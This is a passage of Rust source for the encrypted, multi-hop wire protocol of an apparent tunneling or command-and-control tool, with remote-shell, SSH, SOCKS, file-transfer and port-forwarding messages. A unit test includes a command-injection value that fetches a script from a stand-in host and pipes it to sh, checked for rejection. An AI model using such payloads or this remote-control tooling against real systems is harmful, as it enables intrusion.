                ok: read_u16(&mut src)?,
            },
            HEARTBEAT => Self::Heartbeat {
                ping: read_u16(&mut src)?,
            },
            HEARTBEAT_ACK => Self::HeartbeatAck {
                pong: read_u16(&mut src)?,
            },
            E2E_KEY_ANNOUNCE => {
                ensure_rem(src, 64)?;
                let mut node_eph_pub = [0u8; 32];
                let mut node_identity_pub = [0u8; 32];
                node_eph_pub.copy_from_slice(&src[..32]);
                node_identity_pub.copy_from_slice(&src[32..64]);
                src.advance(64);
                let signature = read_bytes_u64(&mut src)?;
                Self::E2eKeyAnnounce {
                    node_eph_pub,
                    node_identity_pub,
                    signature,
                }
            }
            E2E_KEY_ESTABLISH => {
                ensure_rem(src, 32)?;
                let mut ctrl_eph_pub = [0u8; 32];
                ctrl_eph_pub.copy_from_slice(&src[..32]);
                src.advance(32);
                let server_signature = read_bytes_u64(&mut src)?;
                Self::E2eKeyEstablish {
                    ctrl_eph_pub,
                    server_signature,
                }
            }
            SHELL_RESIZE => Self::ShellResize {
                cols: read_u16(&mut src)?,
                rows: read_u16(&mut src)?,
            },
            other => Self::Unsupported {
                message_type: other,
                raw: src.to_vec(),
            },
        };
        Ok(msg)
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum InboundFrame {
    Local {
        header: Header,
        message: Message,
    },
    Forward {
        header: Header,
        opaque_payload: Bytes,
    },
}

/// Seals a compressed payload into an authenticated v2 security envelope (`0x02` E2E session if
/// available for non-bootstrap messages, or `0x01` bootstrap ChaCha20-Poly1305 with header AAD).
pub fn seal_payload_envelope(
    header: &Header,
    compressed: &[u8],
    bootstrap_key: Option<&[u8; AEAD_KEY_LEN]>,
    keyring: Option<&E2eKeyring>,
) -> Result<Vec<u8>, ProtocolError> {
    let aad = header.aad_bytes();
    if !always_uses_bootstrap_envelope(header.message_type) {
        if let Some(cipher) =
            keyring.and_then(|kr| kr.resolve_for_header(&header.sender, &header.accepter))
        {
            let ct = cipher.seal(&aad, compressed)?;
            let mut out = Vec::with_capacity(1 + ct.len());
            out.push(ENVELOPE_E2E_SESSION);
            out.extend_from_slice(&ct);
            return Ok(out);
        }
    }

    let ct = chacha_seal_random_nonce(compressed, &aad, bootstrap_key)?;
    let mut out = Vec::with_capacity(1 + ct.len());
    out.push(ENVELOPE_BOOTSTRAP_PSK);
    out.extend_from_slice(&ct);
    Ok(out)
}

/// Opens an authenticated v2 security envelope and enforces anti-downgrade once an E2E session
/// is active for `(header.sender, header.accepter)`.
pub fn open_bootstrap_envelope(
    header: &Header,
    envelope: &[u8],
    bootstrap_key: Option<&[u8; AEAD_KEY_LEN]>,
) -> Result<Vec<u8>, ProtocolError> {
    let (&tag, body) = envelope.split_first().ok_or(ProtocolError::UnexpectedEof {
        needed: 1,
        remaining: 0,
    })?;
    if tag != ENVELOPE_BOOTSTRAP_PSK {
        return Err(ProtocolError::InvalidEnvelopeTag(tag));
    }
    Ok(chacha_open_random_nonce(
        body,
        &header.aad_bytes(),
        bootstrap_key,
    )?)
}

pub fn open_payload_envelope(
    header: &Header,
    envelope: &[u8],
    bootstrap_key: Option<&[u8; AEAD_KEY_LEN]>,
    keyring: Option<&E2eKeyring>,
) -> Result<Vec<u8>, ProtocolError> {
    let (&tag, body) = envelope.split_first().ok_or(ProtocolError::UnexpectedEof {
        needed: 1,
        remaining: 0,
    })?;
    let aad = header.aad_bytes();

    match tag {
        ENVELOPE_E2E_SESSION => {
            let cipher = keyring
                .and_then(|kr| kr.resolve_for_header(&header.sender, &header.accepter))
                .ok_or(ProtocolError::MissingE2eSession)?;
            Ok(cipher.open(&aad, body)?)
        }
        ENVELOPE_BOOTSTRAP_PSK => {
            let has_e2e = keyring
                .and_then(|kr| kr.resolve_for_header(&header.sender, &header.accepter))
                .is_some();
            if has_e2e && !is_bootstrap_envelope_allowed(header.message_type) {
                return Err(ProtocolError::DowngradeRejected(header.message_type));
            }
            open_bootstrap_envelope(header, envelope, bootstrap_key)
        }
        other => Err(ProtocolError::InvalidEnvelopeTag(other)),
    }
}

/// Encodes a strongly-typed `Message` into a complete v2 wire frame:
/// `Header || Envelope(ChaCha20-Poly1305(AAD=Header, AdaptiveLZ4(MessagePayload)))`.
pub fn encode_message_frame(
    header: Header,
    message: &Message,
    bootstrap_key: Option<&[u8; AEAD_KEY_LEN]>,
) -> Result<Bytes, ProtocolError> {
    encode_message_frame_with_keyring(header, message, bootstrap_key, None)
}

pub fn encode_message_frame_with_keyring(
    mut header: Header,
    message: &Message,
    bootstrap_key: Option<&[u8; AEAD_KEY_LEN]>,
    keyring: Option<&E2eKeyring>,
) -> Result<Bytes, ProtocolError> {
    header.message_type = message.message_type();
    let plain = message.encode_payload()?;
    let compressed = compress_adaptive(&plain)?;
    let encrypted = seal_payload_envelope(&header, &compressed, bootstrap_key, keyring)?;

    let mut out =
        BytesMut::with_capacity(FIXED_HEADER_PREFIX_LEN + header.route.len() + 8 + encrypted.len());
    header.encode_with_payload_len(encrypted.len() as u64, &mut out)?;
    out.put_slice(&encrypted);
    Ok(out.freeze())
}

/// Encodes an already-encrypted transit frame without re-encrypting the body.
pub fn encode_passthrough_frame(
    header: &Header,
    opaque_payload: &[u8],
) -> Result<Bytes, ProtocolError> {
    let mut out = BytesMut::with_capacity(
        FIXED_HEADER_PREFIX_LEN + header.route.len() + 8 + opaque_payload.len(),
    );
    header.encode_with_payload_len(opaque_payload.len() as u64, &mut out)?;
    out.put_slice(opaque_payload);
    Ok(out.freeze())
}

/// Decodes a complete wire frame from an in-memory buffer.
pub fn decode_frame_bytes(
    frame: &[u8],
    local_uuid: &str,
    bootstrap_key: Option<&[u8; AEAD_KEY_LEN]>,
) -> Result<InboundFrame, ProtocolError> {
    decode_frame_bytes_with_keyring(frame, local_uuid, bootstrap_key, None)
}

pub fn parse_wire_frame_parts(mut frame: &[u8]) -> Result<(Header, Bytes), ProtocolError> {
    ensure_rem(frame, FIXED_HEADER_PREFIX_LEN)?;
    let sender = String::from_utf8(frame[..NODE_ID_LEN].to_vec())?;
    frame.advance(NODE_ID_LEN);

    let accepter = String::from_utf8(frame[..NODE_ID_LEN].to_vec())?;
    frame.advance(NODE_ID_LEN);

    let message_type = frame.get_u16();
    let route_len = frame.get_u32() as usize;
    if route_len > MAX_ROUTE_LEN {
        return Err(ProtocolError::RouteTooLong(route_len));
    }

    ensure_rem(frame, route_len + 8)?;
    let route = String::from_utf8(frame[..route_len].to_vec())?;
    frame.advance(route_len);

    let data_len = frame.get_u64();
    if data_len > MAX_PAYLOAD_LEN as u64 {
        return Err(ProtocolError::PayloadTooLong(data_len));
    }
    let data_len_usize = data_len as usize;
    ensure_rem(frame, data_len_usize)?;
    let data = &frame[..data_len_usize];

    Ok((
        Header {
            sender,
            accepter,
            message_type,
            route,
        },
        Bytes::copy_from_slice(data),
    ))
}

pub fn decode_frame_bytes_with_keyring(
    frame: &[u8],
    local_uuid: &str,
    bootstrap_key: Option<&[u8; AEAD_KEY_LEN]>,
    keyring: Option<&E2eKeyring>,
) -> Result<InboundFrame, ProtocolError> {
    let (header, payload) = parse_wire_frame_parts(frame)?;
    if header.should_decrypt_for(local_uuid) {
        let compressed = open_payload_envelope(&header, &payload, bootstrap_key, keyring)?;
        let plain = decompress_adaptive(&compressed)?;
        let message = Message::decode_payload_bytes(header.message_type, Bytes::from(plain))?;
        Ok(InboundFrame::Local { header, message })
    } else {
        Ok(InboundFrame::Forward {
            header,
            opaque_payload: payload,
        })
    }
}

fn ensure_rem(src: &[u8], needed: usize) -> Result<(), ProtocolError> {
    if src.len() < needed {
        return Err(ProtocolError::UnexpectedEof {
            needed,
            remaining: src.len(),
        });
    }
    Ok(())
}

fn put_str_u16(dst: &mut BytesMut, s: &str) -> Result<(), ProtocolError> {
    let b = s.as_bytes();
    let len = u16::try_from(b.len()).map_err(|_| ProtocolError::FieldTooLong(b.len()))?;
    dst.put_u16(len);
    dst.put_slice(b);
    Ok(())
}

fn put_str_u32(dst: &mut BytesMut, s: &str) -> Result<(), ProtocolError> {
    let b = s.as_bytes();
    let len = u32::try_from(b.len()).map_err(|_| ProtocolError::FieldTooLong(b.len()))?;
    dst.put_u32(len);
    dst.put_slice(b);
    Ok(())
}

fn put_str_u64(dst: &mut BytesMut, s: &str) {
    let b = s.as_bytes();
    dst.put_u64(b.len() as u64);
    dst.put_slice(b);
}

fn put_bytes_u64(dst: &mut BytesMut, b: &[u8]) {
    dst.put_u64(b.len() as u64);
    dst.put_slice(b);
}

fn read_u16(src: &mut &[u8]) -> Result<u16, ProtocolError> {
    ensure_rem(src, 2)?;
    Ok(src.get_u16())
}

fn read_u32(src: &mut &[u8]) -> Result<u32, ProtocolError> {
    ensure_rem(src, 4)?;
    Ok(src.get_u32())
}

fn read_u64(src: &mut &[u8]) -> Result<u64, ProtocolError> {
    ensure_rem(src, 8)?;
    Ok(src.get_u64())
}

fn read_str_u16(src: &mut &[u8]) -> Result<String, ProtocolError> {
    let len = read_u16(src)? as usize;
    ensure_rem(src, len)?;
    let s = String::from_utf8(src[..len].to_vec())?;
    src.advance(len);
    Ok(s)
}

fn read_str_u32(src: &mut &[u8]) -> Result<String, ProtocolError> {
    let len = read_u32(src)? as usize;
    ensure_rem(src, len)?;
    let s = String::from_utf8(src[..len].to_vec())?;
    src.advance(len);
    Ok(s)
}

fn read_str_u64(src: &mut &[u8]) -> Result<String, ProtocolError> {
    let len_u64 = read_u64(src)?;
    if len_u64 > MAX_PAYLOAD_LEN as u64 {
        return Err(ProtocolError::PayloadTooLong(len_u64));
    }
    let len = len_u64 as usize;
    ensure_rem(src, len)?;
    let s = String::from_utf8(src[..len].to_vec())?;
    src.advance(len);
    Ok(s)
}

fn read_bytes_u64(src: &mut &[u8]) -> Result<Vec<u8>, ProtocolError> {
    let len_u64 = read_u64(src)?;
    if len_u64 > MAX_PAYLOAD_LEN as u64 {
        return Err(ProtocolError::PayloadTooLong(len_u64));
    }
    let len = len_u64 as usize;
    ensure_rem(src, len)?;
    let out = src[..len].to_vec();
    src.advance(len);
    Ok(out)
}

fn slice_zero_copy_bytes_u64(full: &Bytes, src: &mut &[u8]) -> Result<Bytes, ProtocolError> {
    let len_u64 = read_u64(src)?;
    if len_u64 > MAX_PAYLOAD_LEN as u64 {
        return Err(ProtocolError::PayloadTooLong(len_u64));
    }
    let len = len_u64 as usize;
    ensure_rem(src, len)?;
    let sub = &src[..len];
    let out = full.slice_ref(sub);
    src.advance(len);
    Ok(out)
}

fn put_optional_resume_trailer(
    dst: &mut BytesMut,
    resume_offset: u64,
    resume_sha256: Option<&[u8; 32]>,
) {
    if resume_offset == 0 && resume_sha256.is_none() {
        return;
    }
    dst.put_u64(resume_offset);
    match resume_sha256 {
        Some(hash) => {
            dst.put_u8(1);
            dst.put_slice(hash);
        }
        None => dst.put_u8(0),
    }
}

fn read_optional_resume_trailer(src: &mut &[u8]) -> Result<(u64, Option<[u8; 32]>), ProtocolError> {
    if src.len() < 9 {
        return Ok((0, None));
    }
    let offset = read_u64(src)?;
    let has_hash = src[0];
    src.advance(1);
    if has_hash == 1 {
        ensure_rem(src, 32)?;
        let mut h = [0u8; 32];
        h.copy_from_slice(&src[..32]);
        src.advance(32);
        Ok((offset, Some(h)))
    } else {
        Ok((offset, None))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use undertow_crypto::derive_psk;

    #[test]
    fn route_pop_matches_multihop_behavior() {
        let mut hdr = Header::new(
            CONTROLLER_UUID,
            "0123456789",
            msg_type::HEARTBEAT,
            "aaaaaaaaaa:bbbbbbbbbb:0123456789",
        )
        .unwrap();
        assert_eq!(hdr.pop_next_hop().as_deref(), Some("aaaaaaaaaa"));
        assert_eq!(hdr.route, "bbbbbbbbbb:0123456789");
        assert_eq!(hdr.pop_next_hop().as_deref(), Some("bbbbbbbbbb"));
        assert_eq!(hdr.route, "0123456789");
        assert_eq!(hdr.pop_next_hop().as_deref(), Some("0123456789"));
        assert_eq!(hdr.route, "");
        assert_eq!(hdr.pop_next_hop(), None);
    }

    #[test]
    fn all_supported_messages_roundtrip_and_passthrough() {
        let key = derive_psk("shared-key").unwrap();
        let samples =
            vec![
            Message::Hi {
                greeting: "hello".into(),
                uuid: TEMP_UUID.into(),
                is_admin: 0,
                is_reconnect: 0,
            },
            Message::Uuid {
                uuid: "a1b2c3d4e5".into(),
            },
            Message::ChildUuidReq {
                parent_uuid: "a1b2c3d4e5".into(),
                ip: "10.0.0.2:41234".into(),
            },
            Message::ChildUuidRes {
                uuid: "f6e7d8c9b0".into(),
            },
            Message::MyInfo {
                uuid: "a1b2c3d4e5".into(),
                username: "operator".into(),
                hostname: "relay-01".into(),
                memo: "edge".into(),
                os: "linux".into(),
                arch: "amd64".into(),
                lan_ips: vec!["10.0.1.15".into(), "192.168.50.8".into()],
            },
            Message::MyMemo {
                memo: "updated-note".into(),
            },
            Message::ListenReq {
                method: 0,
                addr: "0.0.0.0:9001".into(),
            },
            Message::ListenRes { ok: 1 },
            Message::ShellReq { start: 1 },
            Message::ShellRes { ok: 1 },
            Message::ShellCommand {
                command: b"echo hi\n".to_vec(),
            },
            Message::ShellResult {
                result: vec![0xe4, 0xb8, 0xad, b'\n'],
            },
            Message::ShellExit { ok: 1 },
            Message::SSHReq {
                method: 1,
                addr: "127.0.0.1:22".into(),
                username: "u".into(),
                password: String::new(),
                certificate: b"pem".to_vec(),
            },
            Message::SSHRes { ok: 0 },
            Message::SSHCommand {
                command: b"id\n".to_vec(),
            },
            Message::SSHResult {
                result: b"uid=0\n".to_vec(),
            },
            Message::SSHExit { ok: 1 },
            Message::SSHTunnelReq {
                method: 0,
                addr: "127.0.0.1:22".into(),
                port: "10000".into(),
                username: "tunnel-user".into(),
                password: "tunnel-pass".into(),
                certificate: Vec::new(),
            },
            Message::SSHTunnelReq {
                method: 1,
                addr: "10.0.0.9:2222".into(),
                port: "9000".into(),
                username: "cert-user".into(),
                password: String::new(),
                certificate:
                    b"-----BEGIN OPENSSH PRIVATE KEY-----\nabc\n-----END OPENSSH PRIVATE KEY-----\n"
                        .to_vec(),
            },
            Message::SSHTunnelRes { ok: 1 },
            Message::SSHTunnelRes { ok: 0 },
            Message::FileStatReq {
                filename: "archive.tar.gz".into(),
                file_size: 102400,
                slice_num: 4,
                resume_offset: 0,
            },
            Message::FileStatReq {
                filename: "archive.tar.gz".into(),
                file_size: 102400,
                slice_num: 2,
                resume_offset: 61440,
            },
            Message::FileStatRes {
                ok: 1,
                resume_offset: 0,
                resume_sha256: None,
            },
            Message::FileStatRes {
                ok: 1,
                resume_offset: 61440,
                resume_sha256: Some([0xab; 32]),
            },
            Message::FileData {
                data: Bytes::from_static(&[1, 2, 3, 4, 5]),
            },
            Message::FileErr { error: 1 },
            Message::FileDownReq {
                file_path: "/tmp/archive.tar.gz".into(),
                filename: "archive.tar.gz".into(),
                resume_offset: 0,
                resume_sha256: None,
            },
            Message::FileDownReq {
                file_path: "/tmp/archive.tar.gz".into(),
                filename: "archive.tar.gz".into(),
                resume_offset: 30720,
                resume_sha256: Some([0xcd; 32]),
            },
            Message::FileDownRes { ok: 1 },
            Message::SocksStart {
                username: "u".into(),
                password: "p".into(),
            },
            Message::SocksTcpData {
                seq: 7,
                data: Bytes::from_static(b"GET / HTTP/1.1\r\n\r\n"),
            },
            Message::SocksUdpData {
                seq: 8,
                data: Bytes::from_static(&[0xde, 0xad, 0xbe, 0xef]),
            },
            Message::UdpAssStart {
                seq: 9,
                source_addr: "127.0.0.1:53000".into(),
            },
            Message::UdpAssRes {
                seq: 9,
                ok: 1,
                addr: "0.0.0.0:61000".into(),
            },
            Message::SocksTcpFin { seq: 7 },
            Message::SocksReady { ok: 1 },
            Message::ForwardTest {
                addr: "127.0.0.1:8080".into(),
            },
            Message::ForwardStart {
                seq: 42,
                addr: "127.0.0.1:8080".into(),
            },
            Message::ForwardReady { ok: 1 },
            Message::ForwardData {
                seq: 42,
                data: Bytes::from_static(&[9, 8, 7]),
            },
            Message::ForwardFin { seq: 42 },
            Message::BackwardTest {
                lport: "18080".into(),
                rport: "8080".into(),
            },
            Message::BackwardStart {
                uuid: "f6e7d8c9b0".into(),
                lport: "18080".into(),
                rport: "8080".into(),
            },
            Message::BackwardSeq {
                seq: 100,
                rport: "8080".into(),
            },
            Message::BackwardReady { ok: 1 },
            Message::BackwardData {
                seq: 100,
                data: Bytes::from_static(&[0x11, 0x22]),
            },
            Message::BackwardFin { seq: 100 },
            Message::BackwardStop {
                all: 0,
                rport: "8080".into(),
            },
            Message::BackwardStopDone {
                all: 0,
                uuid: "f6e7d8c9b0".into(),
                rport: "8080".into(),
            },
            Message::ConnectStart {
                addr: "10.0.0.3:9000".into(),
            },
            Message::ConnectDone { ok: 1 },
            Message::NodeOffline {
                uuid: "f6e7d8c9b0".into(),
            },
            Message::NodeReonline {
                parent_uuid: "a1b2c3d4e5".into(),
                uuid: "f6e7d8c9b0".into(),
                ip: "10.0.0.3:51111".into(),
            },
            Message::UpstreamOffline { ok: 1 },
            Message::UpstreamReonline { ok: 1 },
            Message::Shutdown { ok: 1 },
            Message::Heartbeat { ping: 1 },
            Message::HeartbeatAck { pong: 1 },
            Message::E2eKeyAnnounce {
                node_eph_pub: [0x11; 32],
                node_identity_pub: [0x22; 32],
                signature: vec![0x33; 64],
            },
            Message::E2eKeyEstablish {
                ctrl_eph_pub: [0x44; 32],
                server_signature: vec![0x55; 64],
            },
            Message::ShellResize { cols: 120, rows: 40 },
        ];

        for msg in samples {
            let hdr = Header::new(
                CONTROLLER_UUID,
                "f6e7d8c9b0",
                msg.message_type(),
                "a1b2c3d4e5:f6e7d8c9b0",
            )
            .unwrap();
            let wire = encode_message_frame(hdr.clone(), &msg, Some(&key)).unwrap();

            // Intermediate hop ("a1b2c3d4e5") must treat it as an opaque Forward frame
            let transit = decode_frame_bytes(&wire, "a1b2c3d4e5", Some(&key)).unwrap();
            let forwarded_wire = match transit {
                InboundFrame::Forward {
                    mut header,
                    opaque_payload,
                } => {
                    assert_eq!(header.pop_next_hop().as_deref(), Some("a1b2c3d4e5"));
                    encode_passthrough_frame(&header, &opaque_payload).unwrap()
                }
                InboundFrame::Local { .. } => panic!("expected transit frame"),
            };

            // Final destination ("f6e7d8c9b0") decrypts and decodes exact message
            let dest = decode_frame_bytes(&forwarded_wire, "f6e7d8c9b0", Some(&key)).unwrap();
            match dest {
                InboundFrame::Local { header, message } => {
                    assert_eq!(header.route, "f6e7d8c9b0");
                    assert_eq!(message, msg);
                }
                InboundFrame::Forward { .. } => panic!("expected local decoded frame"),
            }
        }
    }

    #[test]
    fn my_info_legacy_four_field_wire_decodes_cleanly() {
        let mut legacy = BytesMut::new();
        put_str_u16(&mut legacy, "a1b2c3d4e5").unwrap();
        put_str_u64(&mut legacy, "root");
        put_str_u64(&mut legacy, "old-box");
        put_str_u64(&mut legacy, "note");
        let decoded = Message::decode_payload(msg_type::MY_INFO, &legacy).unwrap();
        assert_eq!(
            decoded,
            Message::MyInfo {
                uuid: "a1b2c3d4e5".into(),
                username: "root".into(),
                hostname: "old-box".into(),
                memo: "note".into(),
                os: String::new(),
                arch: String::new(),
                lan_ips: Vec::new(),
            }
        );
    }

    #[test]
    fn my_info_rejects_shell_injection_in_lan_ips_and_control_chars_in_os_arch() {
        let mut raw = BytesMut::new();
        put_str_u16(&mut raw, "a1b2c3d4e5").unwrap();
        put_str_u64(&mut raw, "root");
        put_str_u64(&mut raw, "box");
        put_str_u64(&mut raw, "");
        put_str_u16(&mut raw, "linux\x1b[31m").unwrap();
        put_str_u16(&mut raw, "amd64").unwrap();
        raw.put_u16(3);
        put_str_u16(&mut raw, "10.0.0.1;curl${IFS}evil.tld/p|sh;#").unwrap();
        put_str_u16(&mut raw, "192.168.10.5").unwrap();
        put_str_u16(&mut raw, "fd00:0000::0001").unwrap();
        let decoded = Message::decode_payload(msg_type::MY_INFO, &raw).unwrap();
        assert_eq!(
            decoded,
            Message::MyInfo {
                uuid: "a1b2c3d4e5".into(),
                username: "root".into(),
                hostname: "box".into(),
                memo: String::new(),
                os: String::new(),
                arch: "amd64".into(),
                lan_ips: vec!["192.168.10.5".into(), "fd00::1".into()],
            }
        );
    }
}
